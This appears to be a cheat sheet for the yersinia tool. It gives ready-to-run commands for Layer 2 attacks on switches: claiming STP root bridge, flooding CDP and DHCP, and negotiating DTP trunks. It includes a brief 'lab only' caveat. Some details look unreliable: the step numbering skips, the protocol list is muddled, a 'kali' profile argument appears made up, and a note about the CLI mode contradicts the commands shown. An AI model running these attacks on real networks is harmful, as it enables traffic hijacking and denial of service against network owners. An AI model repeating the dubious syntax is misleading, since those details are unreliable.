# Introduction
+ yersinia attacks Layer 2 switch protocols: STP, CDP, DTP, DTP-port/DSTP (DHCP snooping), VTP, HSRP, and more.
+ All-in-one GUI (`-G`) or ncurses (`-I`) interface, plus CLI for scripted attacks.
+ Demonstrates how trusting L2 control protocols are — you can fake a bridge root, kill HSRP, etc.
+ A staple of "switch hardening" demos; use ONLY in lab networks.

# Commands
1. **Launch the ncurses (terminal) version:**
```bash
$ sudo yersinia -I
```
+ Navigate with function keys: `h` for help, pick a protocol tab, launch attacks.

2. **Launch the GTK GUI (over ssh use -X forwarding):**
```bash
$ sudo yersinia kali -G
```
+ `kali` is the profile/section name in the config; `-G` starts the graphical interface.

3. **Attack a switch with STP — claim to be the root bridge:**
```bash
$ sudo yersinia stp -attack 0 -i eth0
```
+ Attack 0 sends "I am root" BPDU flood; in lab switches watch rootbridge change.

4. **Attack with CDP (Cisco Discovery Protocol) flood:**
```bash
$ sudo yersinia cdp -attack 1 -i eth0
```
+ Floods CDP packets to fill switch CPU or spam neighbours' tables.

6. **List all attacks per protocol from the CLI:**
```bash
$ yersinia stp -list
```
+ Or flood DHCP / negotiate DTP for trunking: `sudo yersinia dhcp -attack 1 -i eth0`, `sudo yersinia dtp -attack 2 -i eth0`.

## Options
+ `-I` — interactive ncurses; `-G` — GTK GUI; plain CLI is `yersinia <proto> -attack NN`.
+ `-i IFACE` — enable capture/injection on the interface.
+ `kali` — a named config "section" — `yersinia kali -G` starts with that profile.
+ `-l FILE` — write the log/attacker report to a file.

## Notes
+ Install on Kali: `apt install yersinia`.
+ Arch: `pacman -S yersinia`, or `yay -S yersinia(-git)` if your branch drops it.
+ Starting without `-I`/`-G` on the CLI gives errors — be explicit about the mode you want.
+ Root privileges are required — L2 packet injection needs raw socket access.
+ Some protocols in yersinia docs are misspelled (e.g. "DSTP") — treat the listing as covering the relevant Cisco-ish protocols: STP, DTP, DHCP, CDP, VTP, HSRP, GLBP.
